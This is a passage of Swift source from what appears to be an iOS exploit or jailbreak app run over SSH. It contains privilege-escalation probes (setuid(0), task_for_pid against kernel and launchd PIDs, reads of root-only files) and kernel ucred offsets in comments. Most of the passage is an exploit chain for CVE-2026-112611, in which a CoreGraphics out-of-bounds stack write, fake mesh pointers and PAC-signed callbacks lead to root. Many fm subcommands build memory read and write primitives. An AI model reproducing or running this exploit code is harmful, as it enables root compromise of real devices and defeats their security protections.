        typealias SendFn = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias DictFn = @convention(c) (UnsafeMutableRawPointer?, UnsafePointer<UnsafeRawPointer?>?, Int) -> UnsafeMutableRawPointer?
        typealias DescFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
        typealias HandlerFn = @convention(c) (UnsafeMutableRawPointer?, @escaping @convention(block) (UnsafeMutableRawPointer?) -> Void) -> Void

        guard let h = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW) else {
            return "xpcprobe: libxpc not loadable\n"
        }
        func bind<T>(_ name: String, _ type: T.Type) -> T? {
            guard let s = dlsym(h, name) else { return nil }
            return unsafeBitCast(s, to: T.self)
        }
        guard let create = bind("xpc_connection_create_mach_service", CreateFn.self),
              let resume = bind("xpc_connection_resume", ResumeFn.self),
              let cancel = bind("xpc_connection_cancel", CancelFn.self),
              let getpid = bind("xpc_connection_get_pid", GetPidFn.self),
              let sendSync = bind("xpc_connection_send_message_with_reply_sync", SendFn.self),
              let dictCreate = bind("xpc_dictionary_create", DictFn.self),
              let setHandler = bind("xpc_connection_set_event_handler", HandlerFn.self),
              let describe = bind("xpc_copy_description", DescFn.self) else {
            return "xpcprobe: libxpc symbols missing\n"
        }

        var out = "xpc mach-lookup probe (uid \(getuid()))\n"
        for n in names {
            guard let conn = n.withCString({ create($0, nil, 0) }) else {
                out += "  \(n): create failed\n"
                continue
            }
            let noop: @convention(block) (UnsafeMutableRawPointer?) -> Void = { _ in }
            setHandler(conn, noop)
            resume(conn)
            let empty = dictCreate(nil, nil, 0)
            let reply = sendSync(conn, empty)
            let pid = getpid(conn)
            var note = "no reply"
            if let r = reply, let c = describe(r) {
                note = String(cString: c)
                free(c)
            }
            out += "  \(n): pid=\(pid) reply=\(note)\n"
            cancel(conn)
        }
        return out
    }

    /// The child exits in JBAppApp.init before constructing any UI or helper
    /// service; this exercises an app-bundle child rather than the sandbox-
    /// denied /bin/sh path used by SSH exec requests.
    private func cmdSpawnProbe(args: [String]) -> String {
        let iterations = min(max(Int(args.first ?? "1") ?? 1, 1), 16)
        guard let path = Bundle.main.executableURL?.path else {
            return "spawnprobe: no app executable path\n"
        }
        var spawned = 0
        var exited = 0
        var spawnErrors: [Int32: Int] = [:]
        var waitErrors: [Int32: Int] = [:]

        for _ in 0..<iterations {
            var pid: pid_t = 0
            let rc: Int32 = path.withCString { cpath in
                guard let argv0 = strdup(cpath),
                      let argv1 = strdup("--spawn-child-exit") else {
                    return ENOMEM
                }
                defer { free(argv0); free(argv1) }
                var argv: [UnsafeMutablePointer<CChar>?] = [argv0, argv1, nil]
                return argv.withUnsafeMutableBufferPointer { buf in
                    posix_spawn(&pid, cpath, nil, nil, buf.baseAddress, environ)
                }
            }
            guard rc == 0 else {
                spawnErrors[rc, default: 0] += 1
                continue
            }
            spawned += 1
            var status: Int32 = 0
            if waitpid(pid, &status, 0) == pid && status == 0 {
                exited += 1
            } else {
                waitErrors[errno, default: 0] += 1
            }
        }
        return "spawnprobe: image=app-bundle iterations=\(iterations) spawned=\(spawned) child_exit0=\(exited) spawnErrors=\(spawnErrors) waitErrors=\(waitErrors) uid=\(getuid())\n"
    }

    /// Exercise the exact proc_info -> PROC_PIDTASKINFO -> fill_taskprocinfo
    /// path identified by the 24A446 call graph. Uses only this process's PID,
    /// a correctly sized output buffer, and a bounded iteration count.
    private func cmdTaskInfoProbe(args: [String]) -> String {
        let iterations = min(max(Int(args.first ?? "1") ?? 1, 1), 4096)
        let pid = getpid()
        var buffer = [UInt64](repeating: 0, count: 12) // sizeof(proc_taskinfo)=96
        let bytes = Int32(MemoryLayout<UInt64>.size * buffer.count)
        var ok = 0
        var short = 0
        var errors: [Int32: Int] = [:]
        for _ in 0..<iterations {
            let result = buffer.withUnsafeMutableBytes { raw in
                c_proc_pidinfo(pid, 4 /* PROC_PIDTASKINFO */, 0, raw.baseAddress!, bytes)
            }
            if result == bytes {
                ok += 1
            } else if result >= 0 {
                short += 1
            } else {
                errors[errno, default: 0] += 1
            }
        }
        return "taskinfoprobe: call=proc_info(336) flavor=PROC_PIDTASKINFO(4) pid=self(\(pid)) bytes=\(bytes) iterations=\(iterations) full=\(ok) short=\(short) errors=\(errors) uid=\(getuid())\n"
    }

    /// The honest root probe: setuid(0) from a mobile process fails on
    /// iOS 27.x (the kernel denies it without the ucred patch). Reports
    /// the REAL outcome and what is missing — no fake success.
    private func cmdUID0() -> String {
        let before = getuid()
        let rc = setuid(0)
        if rc == 0 && getuid() == 0 {
            return "uid \(before) → 0 — the ucred patch is live\n"
        }
        let err = String(cString: strerror(errno))
        return """
            setuid(0) → rc=\(rc), errno=\(errno) (\(err)); getuid() still \(getuid())
            On iOS 27.x a mobile process cannot setuid(0) from userspace. Root here
            requires the stage-C kernel write primitive to patch this proc's ucred
            (proc →+0x18→ p_proc_ro →+0x28→ p_ucred; cr_uid +0x18 / cr_ruid +0x1c /
            cr_svuid +0x20 → 0 — offsets_27.0.1.json). The primitive is the open
            research milestone (§4E), not a flag we can flip from userspace.
            """
            .appending("\n")
    }

    /// Independent privilege probes — not the SPTM/stage plan. Exercises every
    /// userspace/Mach angle that could flip creds without a kernel write primitive.
    private func cmdTryRoot(args: [String] = []) -> String {
        var lines: [String] = ["tryroot — off-book probes (uid=\(getuid()) euid=\(geteuid()))"]
        func note(_ s: String) { lines.append("  " + s) }

        let su = setuid(0); note("setuid(0) rc=\(su) errno=\(errno) uid=\(getuid())")
        let se = seteuid(0); note("seteuid(0) rc=\(se) errno=\(errno) euid=\(geteuid())")
        _ = seteuid(getuid())
        let sr = setreuid(0, 0); note("setreuid(0,0) rc=\(sr) errno=\(errno) uid=\(getuid())")

        let paths = ["/var/root", "/var/root/.", "/private/var/root",
                     "/usr/libexec/sshd", "/etc/sudoers"]
        for p in paths {
            let fd = open(p, O_RDONLY)
            if fd >= 0 {
                note("open(\(p)) OK fd=\(fd) — unexpected")
                close(fd)
            } else {
                note("open(\(p)) errno=\(errno)")
            }
        }

        guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY),
              let fTask = dlsym(lib, "mach_task_self_"),
              let fTfp = dlsym(lib, "task_for_pid"),
              let fHost = dlsym(lib, "mach_host_self"),
              let fHsp = dlsym(lib, "host_get_special_port") else {
            note("mach: dlsym failed")
            return lines.joined(separator: "\n") + "\n"
        }
        defer { dlclose(lib) }
        typealias TFP = @convention(c) (UInt32, Int32, UnsafeMutablePointer<UInt32>?) -> Int32
        typealias HSP = @convention(c) (UInt32, Int32, UnsafeMutablePointer<UInt32>?) -> Int32
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        let host = fHost.assumingMemoryBound(to: UInt32.self).pointee
        let tfp = unsafeBitCast(fTfp, to: TFP.self)
        let hsp = unsafeBitCast(fHsp, to: HSP.self)

        var targetPIDs: [Int32] = [0, 1, getpid()]
        for arg in args {
            if let pid = Int32(arg), pid > 0, pid < 1_000_000,
               !targetPIDs.contains(pid) {
                targetPIDs.append(pid)
            }
        }
        for pid: Int32 in targetPIDs {
            var port: UInt32 = 0
            let kr = tfp(task, pid, &port)
            note(String(format: "task_for_pid(%d) kr=0x%x port=0x%x", pid, kr, port))
        }
        if targetPIDs.count > 3 {
            for pid in targetPIDs.dropFirst(3) {
                var bsd = proc_bsdshortinfo()
                let n = c_proc_pidinfo(pid, PROC_PIDT_SHORTBSDINFO, 0, &bsd,
                                        Int32(MemoryLayout<proc_bsdshortinfo>.size))
                if n == Int32(MemoryLayout<proc_bsdshortinfo>.size) {
                    note("proc_pidinfo(\(pid)) ruid=\(bsd.pbsd_ruid) command=\(cstr(bsd.pbsd_comm))")
                } else {
                    note("proc_pidinfo(\(pid)) failed result=\(n) errno=\(errno)")
                }
            }
        }
        for (name, which): (String, Int32) in [("HOST_PRIV", 1), ("HOST_LOCAL", 2)] {
            var port: UInt32 = 0
            let kr = hsp(host, which, &port)
            note(String(format: "host_get_special_port(%@) kr=0x%x port=0x%x", name, kr, port))
        }

        if getuid() == 0 {
            lines.insert("*** uid 0 observed ***", at: 1)
        } else {
            note("verdict: still uid \(getuid()) — no userspace/Mach shortcut on this build")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// peekmem HEXADDR [NQWORDS] — read NQWORDS 8-byte words at HEXADDR in
    /// this process's address space via vm_read_overwrite (a bad address
    /// returns a kern return code instead of crashing the app). The shared
    /// cache — including its dyld-dirtied rw- pages — is mapped in every
    /// process, so a landed out-of-process write is visible here.
    private func cmdPeekMem(args: [String]) -> String {
        guard let first = args.first else {
            return "usage: peekmem HEXADDR [NQWORDS (1..32, default 2)]\n"
        }
        let hex = first.lowercased().hasPrefix("0x") ? String(first.dropFirst(2)) : first
        guard let addr = UInt64(hex, radix: 16) else {
            return "peekmem: bad address: \(first)\n"
        }
        let n = args.count > 1 ? (UInt64(args[1]) ?? 2) : 2
        let words = min(max(n, 1), 32)
        var lines: [String] = []
        var cur = addr
        for _ in 0..<words {
            var buf = [UInt64](repeating: 0, count: 1)
            var outSize: vm_size_t = 0
            let kr = buf.withUnsafeMutableBytes { raw -> kern_return_t in
                vm_read_overwrite(mach_task_self_, vm_address_t(cur), 8,
                                  vm_address_t(UInt(bitPattern: raw.baseAddress)),
                                  &outSize)
            }
            if kr != KERN_SUCCESS {
                lines.append(String(format: "%012llx: UNREADABLE kr=%d\n", cur, kr))
                break
            }
            lines.append(String(format: "%012llx: %016llx\n", cur, buf[0]))
            cur += 8
        }
        return lines.joined()
    }

    /// cgbias — print THIS process's view of the shared-cache slide by
    /// dlsym'ing a known CoreGraphics symbol (unslid 0x183c43f34 on the
    /// 24A446 cache). If different processes report different biases on
    /// one boot, the cache slide is per-process and cross-process address
    /// math must use each side's own bias.
    private func cmdCGBias(args: [String]) -> String {
        let h = dlopen("/System/Library/Frameworks/CoreGraphics.framework/CoreGraphics", RTLD_LAZY)
        guard let h = h else {
            return "cgbias: dlopen CoreGraphics failed: " +
                   String(cString: dlerror()) + "\n"
        }
        guard let p = dlsym(h, "CGColorSpaceCreateDeviceGray") else {
            return "cgbias: dlsym failed: " + String(cString: dlerror()) + "\n"
        }
        let runtime = UInt64(UInt(bitPattern: p))
        let unslid: UInt64 = 0x183c43f34
        let slide = runtime - unslid
        return String(format: "cgsym runtime %#llx unslid %#llx -> slide %#llx (delta %#llx)\n",
                      runtime, unslid, slide, runtime - unslid)
    }

    // MARK: - 112611: CVE-2026-112611 exploitation chain (natsuk1 → uid 0)
    //
    // Chain:
    //   1. OOB write smashes CG stack → spilled mesh pointer overwritten.
    //   2. CG dereferences fake mesh ptr → READ fault → handler maps fake page.
    //   3. Fake page filled with PAC-signed callbacks at every 8-byte slot.
    //   4. CG loads and calls our signed callback → sp_privilege_callback().
    //   5. Callback calls setuid(0)/setgid(0) and records uid.
    //   6. If uid == 0: done.  Otherwise: trigger ExploitCore SPTM campaign
    //      (kern write via DART TOCTOU → KernelElevator ucred patch → uid 0).
    private func cmdShading112611() -> String {
        var r = spby_shading_112611()
        let logStr = withUnsafePointer(to: &r.log) { p in
            String(cString: UnsafeRawPointer(p).assumingMemoryBound(to: CChar.self))
        }
        var lines: [String] = ["112611 — CVE-2026-112611 exploit chain", logStr]

        if r.got_exec {
            lines.append("★★★ CODE EXECUTION CONFIRMED ★★★")
            lines.append("  sp_privilege_callback() fired")
            if r.uid_after == 0 {
                lines.append("  uid=0 ← setuid(0) succeeded — ROOT ACHIEVED via 112611 direct path")
            } else {
                lines.append(String(format: "  uid=%d after setuid(0) — sandbox blocked direct; chaining SPTM TOCTOU", r.uid_after))
                // Sandbox prevented direct setuid(0); chain to kernel write path.
                lines.append("  → launching ExploitCore noCopyDrain campaign for kern rw...")
                // Run the SPTM TOCTOU campaign synchronously on this SSH thread.
                // Uses the same cmdRace path: noCopyDrain + wide buffer + spray.
                let raceOut = cmdRace(args: ["12", "4", "noCopyDrain", "32", "512"])
                lines.append(contentsOf: raceOut.split(separator: "\n", omittingEmptySubsequences: false).map { String($0) })
                let uidNow = getuid()
                if uidNow == 0 {
                    lines.append("★★★ ROOT: uid=0 via 112611→SPTM TOCTOU→KernelElevator ★★★")
                } else {
                    lines.append("  uid=\(uidNow) after campaign (no structured PTE hit yet)")
                }
            }
        } else if r.pac_sigill {
            lines.append("⚠ SIGILL caught — PAC auth failed on fake callback ptr")
            lines.append("  Discriminant mismatch: CG uses a type-blended discriminant.")
            lines.append("  Next step: disassemble BLRAA in _cg_shading_type5_draw to")
            lines.append("  recover the exact type discriminant, then re-sign.")
        } else if r.fault_caught {
            lines.append("fault caught but callback did not fire (fake page not reached)")
        } else if r.oob_confirmed {
            lines.append("OOB write hit but no READ fault intercepted (mesh ptr may be in-bounds VLA)")
        } else {
            lines.append("no fault — trigger did not fire on this build/version")
        }

        if r.oob_confirmed {
            lines.append(String(format: "  fault_page=0x%016llx bytes=%d first=+0x%x",
                                r.fault_page, r.bytes_changed, r.first_offset))
            let hex = withUnsafePointer(to: &r.sample) { p -> String in
                let raw = UnsafeBufferPointer(
                    start: UnsafeRawPointer(p).assumingMemoryBound(to: UInt8.self), count: 32)
                return "  sample: " + raw.map { String(format: "%02x", $0) }.joined()
            }
            lines.append(hex)
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// shading — CVE-2026-112611 app-driven probe loop (see ShadingSelftest.swift).
    ///   shading [BASEHEX] [COUNT] [BASESLOT] [R] [PAD] [nosave]
    /// Defaults: BASESLOT=93 (in-process map), COUNT=3, R=95, PAD=100.
    private func cmdShading(args: [String]) -> String {
        func hex(_ s: String) -> UInt64? {
            UInt64(s.lowercased().hasPrefix("0x") ? String(s.dropFirst(2)) : s,
                   radix: 16)
        }
        if args.first == "sent" {
            let r = args.count > 1 ? (Int(args[1]) ?? 96) : 96
            let top = args.count > 2 ? (Int(args[2]) ?? 95) : 95
            return ShadingSelftest.runSentinel(r: r, topSlot: top)
        }
        if args.first == "rd" {
            // shading rd <ABSOLUTEHEX>            — read *(ABS) via the
            //                                        fault-address channel
            // shading rd rel <+/-OFFSETHEX>        — read *(fp+OFFSET); OFFSET
            //                                        is fp-relative, e.g. -0x2f8
            // Both self-calibrate the draw fp from an in-band trap, so no
            // stale absolute from a previous (different-thread) command.
            if args.count > 1, args[1] == "rel" {
                let raw = args.count > 2 ? args[2] : "0"
                let neg = raw.hasPrefix("-")
                let mag = hex(neg ? String(raw.dropFirst()) : raw) ?? 0
                let off = neg ? -Int64(bitPattern: mag) : Int64(bitPattern: mag)
                return ShadingSelftest.runReadSelf(target: UInt64(bitPattern: off),
                                                   relative: true)
            }
            guard args.count > 1, let t = hex(args[1]) else {
                return "usage: shading rd <ABSOLUTEHEX> | shading rd rel <+/-OFFSETHEX>\n"
            }
            return ShadingSelftest.runReadSelf(target: t, relative: false)
        }
        if args.first == "fm" {
            guard args.count > 1, let target = hex(args[1]) else {
                return "usage: shading fm TARGETHEX [COUNT] [FPOFFHEX]\n"
            }
            let count: UInt64 = args.count > 2 ? (UInt64(args[2]) ?? 3) : 3
            let off: UInt64 = args.count > 3 ? (hex(args[3]) ?? 0x840) : 0x840
            return ShadingSelftest.runFakeMesh(readTarget: target, count: count,
                                               fpOff: off)
        }
        if args.first == "fm3" || args.first == "fm4" || args.first == "fm5" {
            // fm3 M T [C]: fm map + fm2 marker extras, fm-verified records.
            // fm4 M T [C]: same but records value = slot(60) (fm2-style).
            // fm5 M T [S] [B]: same but out[60..62] = slot(36) (fm2 src-window
            //                  ptrs); optional snapshot dollar: S=1 stores the
            //                  post-draw frame scan (write-field diffing).
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0) : 0
            let t: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0) : 0
            let s = args.count > 3 && args[3] == "1"
            let b: UInt64 = args.count > 4 ? (hex(args[4]) ?? 3) : 3
            return ShadingSelftest.runFakeMesh3(
                marker: m, readTarget: t, count: 3,
                recordsSlot60: args.first == "fm4",
                srcSlot36: args.first == "fm5",
                bound: b, snap: s)
        }
        if args.first == "fm2" {
            // fm2 [MARKERHEX] [BOUNDHEX] — bound sweeps mesh+0x48 per fire
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x0000414243444546)
                                           : 0x0000414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            return ShadingSelftest.runFM2Write(marker: m, bound: b)
        }
        if args.first == "fm9" {
            // fm9 [BOUNDHEX] [SPANHEX] [FPOFFHEX] — frame scan: every out-slot
            // gets a unique searchable value (V_k = 0x1000+k), the draw runs
            // with the fault trap, and the journaled frame dump maps out[k] to
            // its real fp-relative address.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x101) : 0x101
            let s: Int    = args.count > 2 ? Int(hex(args[2]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 3 ? (hex(args[3]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: o,
                                               spanBytes: s,
                                               scanMode: true)
        }
        if args.first == "fm17" {
            // fm17 REL — span-start discriminator: out[45..50]=0x1000,
            // out[51]=0xdeadbeef, records=fp+REL. far=0x1000 => span 0 runs;
            // far=0xdeadbeef => the loop starts at span 2.
            let rel: Int64 = args.count > 1 ? (Int64(args[1]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(bound: 0x101, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, recordsPtrRel: rel,
                                               probe2: true)
        }
        if args.first == "fm18" {
            // fm18 MARKER [BOUND] [SCALE] [PTRSCALE] [BASE] [CAP] — write-side probe.
            // records = out[36] (fp-relative, the raw path), so the fill gives
            // src[j] = BASE + SCALE*out[36+j]. With MARKER set to the address of
            // a *mapped* slot that itself holds MARKER, every copy loads from a
            // live page, so the 0x30-byte vertex store at mesh1 + 72*vertex
            // really lands. A later peekmem at fp-0x5a0 reads the write back,
            // and which vertices carry it says where the loop started.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x414243444546) : 0x414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 3) : 3
            let sc: UInt64 = args.count > 3 ? (hex(args[3]) ?? 1) : 1
            let ps: UInt64 = args.count > 4 ? (hex(args[4]) ?? 7) : 7
            let bs: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0) : 0
            let cap: Int   = args.count > 6 ? Int(hex(args[6]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: ps, meshScale: sc,
                                               meshBase: bs, recordsPtrRel: -760,
                                               capBytes: cap)
        }
        if args.first == "fmw" {
            // fmw probe [BOUND]        — zero-dword write to a pattern heap buffer
            // fmw <TARGET> [BOUND]     — zero-dword write to absolute TARGET
            // Surviving-write attempt: scale=0 makes every phase-2 copy source
            // the same mapped base, so the records read-walk cannot fault; the
            // span store base is out[95], so with a small BOUND the loop performs
            // `str wzr,[out95+0xc+16*span]` without running off the frame.
            var target: UInt64 = 0
            var probe = false
            var bi = 1
            if args.count > 1, args[1] == "probe" { probe = true; bi = 2 }
            else { target = hex(args.count > 1 ? args[1] : "0") ?? 0 }
            let b: UInt64 = args.count > bi ? (hex(args[bi]) ?? 3) : 3
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 0, meshBase: 0x1934241a4,
                                               recordsPtrRel: -0x2f8,
                                               paramsBase: probe ? nil : (target &- 0xc),
                                               probeWrite: probe, probeOff: 0xc)
        }
        if args.first == "fmh" {
            // fmh [BOUND] — bounded heap-backed mesh/records/source control.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 3) : 3
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: 1, meshBase: 0,
                                               recordsPtrRel: 0, capBytes: 0)
        }
        if args.first == "fmx" {
            // fmx [BOUND] [RECVAL] — fault at the FIRST phase-2 read
            // (span 0, vertex 0) by making record[0] point at RECVAL
            // (default 0, unmapped). Only span-0's `str wzr,[x22,#0xc]` and
            // record-index stores have run, so the fault-time FRAME shows
            // whether those writes already hit the out[] control slots.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 1) : 1
            let rv: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0) : 0
            var vals = [UInt64](repeating: 0x1934241a4, count: 9)
            vals[0] = rv
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 1, meshBase: 0,
                                               recordsPtrRel: -760,
                                               recordVals: vals)
        }
        if args.first == "fm22" {
            // fm22 [BOUND] [COUNT] [sSLOT=VALHEX ...] [pSLOT=SRCSLOT ...]
            // Post-loop RenderTriangleMesh probe: COUNT=2 exits the Type-5
            // fill loop after the real mesh's two triangles and calls
            // _RenderTriangleMesh with:
            //   x0 = vertex buffer (6 entries), x1 = 6, x2 = out[95],
            //   x3 = out[96] (triangle count), x4 = out[93] (component count).
            // Defaults plant a valid 2-triangle index array in out[85..88],
            // out[95] = &out[85], out[96] = 2, out[93] = 1, out[97] = &out[70].
            var b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x101) : 0x101
            var c: Int = args.count > 2 ? (Int(hex(args[2]) ?? 2) ?? 2) : 2
            var ov: [Int: UInt64] = [:]
            var pov: [Int: Int] = [:]
            ov[85] = 0x0000_0001_0000_0000   // triangle 0: indices 0,1
            ov[86] = 0x0000_0000_0000_0002   // triangle 0: index 2, flag 0
            ov[87] = 0x0000_0004_0000_0003   // triangle 1: indices 3,4
            ov[88] = 0x0000_0000_0000_0005   // triangle 1: index 5, flag 0
            ov[93] = 1                        // x4: component count (raw int)
            ov[96] = UInt64(c)                // x3: triangle count / fill count
            pov[95] = 85                      // x2: index-array pointer
            pov[97] = 70                      // fake mesh pointer
            for a in args.dropFirst(3) {
                guard let eq = a.firstIndex(of: "=") else { continue }
                let ks = String(a[..<eq])
                let vs = String(a[a.index(after: eq)...])
                if ks.hasPrefix("p") || ks.hasPrefix("P") {
                    let n = String(ks.dropFirst())
                    if let k = Int(n), let s = Int(vs) {
                        pov[k] = s
                    }
                } else {
                    if let k = Int(ks), let v = hex(vs) {
                        ov[k] = v
                    }
                }
            }
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               slotOverrides: ov,
                                               slotPtrOverrides: pov)
        }
        if args.first == "fm23" {
            // fm23 [OUTS] [BOUND] [COUNT] [sSLOT=VALHEX ...] [pSLOT=SRCSLOT ...]
            // Reduced-output variant of fm22: with OUTS=89 the vertex5
            // CGFunction write stops at out[88], so out[89] (the saved
            // CGContextRef loaded by the caller after _RenderTriangleMesh)
            // and out[95..97] (real index-array pointer / count / mesh
            // pointer) survive. Tests whether the count=2 post-renderer path
            // can complete without clobbering the saved context pointer.
            let outs: Int = args.count > 1 ? (Int(hex(args[1]) ?? 89) ?? 89) : 89
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int = args.count > 3 ? (Int(hex(args[3]) ?? 2) ?? 2) : 2
            var ov: [Int: UInt64] = [:]
            var pov: [Int: Int] = [:]
            for a in args.dropFirst(4) {
                guard let eq = a.firstIndex(of: "=") else { continue }
                let ks = String(a[..<eq])
                let vs = String(a[a.index(after: eq)...])
                if ks.hasPrefix("p") || ks.hasPrefix("P") {
                    let n = String(ks.dropFirst())
                    if let k = Int(n), let s = Int(vs) {
                        pov[k] = s
                    }
                } else {
                    if let k = Int(ks), let v = hex(vs) {
                        ov[k] = v
                    }
                }
            }
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               slotOverrides: ov,
                                               slotPtrOverrides: pov,
                                               functionOutputs: outs)
        }
        if args.first == "fm24" {
            // fm24 [OUTS] [BOUND] [COUNT] [sK=VALHEX ...] [pK=SRC ...]
            //      [dK=VALHEX ...] [direct=K,K,...] [norange]
            // Generalisation of fm23 for high-output canary/register work:
            //   sK=VAL  slot override (default C0=0,C1=VAL/P encoding)
            //   dK=VAL  slot override via direct C0=VAL,C1=0 (carries huge
            //           finite doubles such as the stack canary)
            //   pK=SRC  slot override = address of slot SRC (fp-relative)
            //   norange omit /Range so direct huge outputs are not clamped
            let outs: Int = args.count > 1 ? (Int(hex(args[1]) ?? 118) ?? 118) : 118
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int = args.count > 3 ? (Int(hex(args[3]) ?? 2) ?? 2) : 2
            var ov: [Int: UInt64] = [:]
            var pov: [Int: Int] = [:]
            var direct: Set<Int> = []
            var omitRange = false
            for a in args.dropFirst(4) {
                if a == "norange" { omitRange = true; continue }
                if a.hasPrefix("direct=") {
                    for part in a.dropFirst(7).split(separator: ",") {
                        if let k = Int(part) { direct.insert(k) }
                    }
                    continue
                }
                guard let eq = a.firstIndex(of: "=") else { continue }
                let ks = String(a[..<eq])
                let vs = String(a[a.index(after: eq)...])
                if ks.hasPrefix("p") || ks.hasPrefix("P") {
                    let n = String(ks.dropFirst())
                    if let k = Int(n), let s = Int(vs) {
                        pov[k] = s
                    }
                } else if ks.hasPrefix("d") || ks.hasPrefix("D") {
                    let n = String(ks.dropFirst())
                    if let k = Int(n), let v = hex(vs) {
                        ov[k] = v
                        direct.insert(k)
                    }
                } else {
                    if let k = Int(ks), let v = hex(vs) {
                        ov[k] = v
                    }
                }
            }
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               slotOverrides: ov,
                                               slotPtrOverrides: pov,
                                               functionOutputs: outs,
                                               directC0Slots: direct,
                                               omitRange: omitRange)
        }
        if args.first == "fm21" {
            // fm21 V [BOUND] [CAP]        — plant out[95] = absolute V.
            // fm21 rel OFF [BOUND] [CAP]  — plant out[95] = leak + OFF, so the
            //   span-write target is correct for the live launch (no stale
            //   absolute from a previous launch). If the span store base is
            //   out[95], the fault/write address is V + 0xc + 16*span; a mapped
            //   V turns `str wzr,[x22,#0xc]` into a real 4-byte zero write at V.
            var pb: UInt64? = nil
            var pbr: Int64? = nil
            var probe = false
            var bi = 2
            if args.count > 1, args[1] == "rel" {
                let raw = args.count > 2 ? args[2] : "0"
                let neg = raw.hasPrefix("-")
                let mag = hex(neg ? String(raw.dropFirst()) : raw) ?? 0
                pbr = neg ? -Int64(bitPattern: mag) : Int64(bitPattern: mag)
                bi = 3
            } else if args.count > 1, args[1] == "probe" {
                // fm21 probe [BOUND] [CAP] — pattern-fill a heap buffer, plant
                // out[95] = probeAddr-0xc, and read the buffer back after the
                // fault: the low 4 bytes of probe[0], probe[2], probe[4], ...
                // must be zeroed by the real span store.
                probe = true
            } else {
                pb = args.count > 1 ? (hex(args[1]) ?? 0) : 0
            }
            let b: UInt64 = args.count > bi ? (hex(args[bi]) ?? 0x101) : 0x101
            let cap: Int   = args.count > bi + 1 ? Int(hex(args[bi + 1]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 1, meshBase: 0,
                                               recordsPtrRel: -760,
                                               recordVals: (3...11).map { _ in 0x1934241a4 },
                                               capBytes: cap, paramsBase: pb,
                                               paramsBaseRel: pbr,
                                               probeWrite: probe)
        }
        if args.first == "fm20" {
            // fm20 [BOUND] [CAP] [R0..R8] — explicit per-record sources. Each
            // Ri is the i-th entry of the records array at out[36], so the fill
            // computes src[i] = Ri and vertex 3*span+i copies from exactly that
            // address. All-zero Ri makes src[i] = 0, which faults the copy at
            // that vertex with far=0: a per-vertex "did we get here" probe.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 4) : 4
            let cap: Int   = args.count > 2 ? Int(hex(args[2]) ?? 0) : 0
            let vals: [UInt64] = (3...11).map { i in
                args.count > i ? (hex(args[i]) ?? 0) : 0
            }
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 1, meshBase: 0,
                                               recordsPtrRel: -760,
                                               recordVals: vals,
                                               capBytes: cap)
        }
        if args.first == "fm19" {
            // fm19 [BOUND] [SCALE] [CAP] — record-index ramp. out[36+i] holds
            // 0x1934241a4 + 8i (nine mapped code addresses, all distinct), so
            // every vertex payload names the records[] index that produced it.
            // One fire therefore maps the whole fill->copy->vertex chain.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 4) : 4
            let sc: UInt64 = args.count > 2 ? (hex(args[2]) ?? 1) : 1
            let cap: Int   = args.count > 3 ? Int(hex(args[3]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, rampMarkers: true,
                                               meshScale: sc,
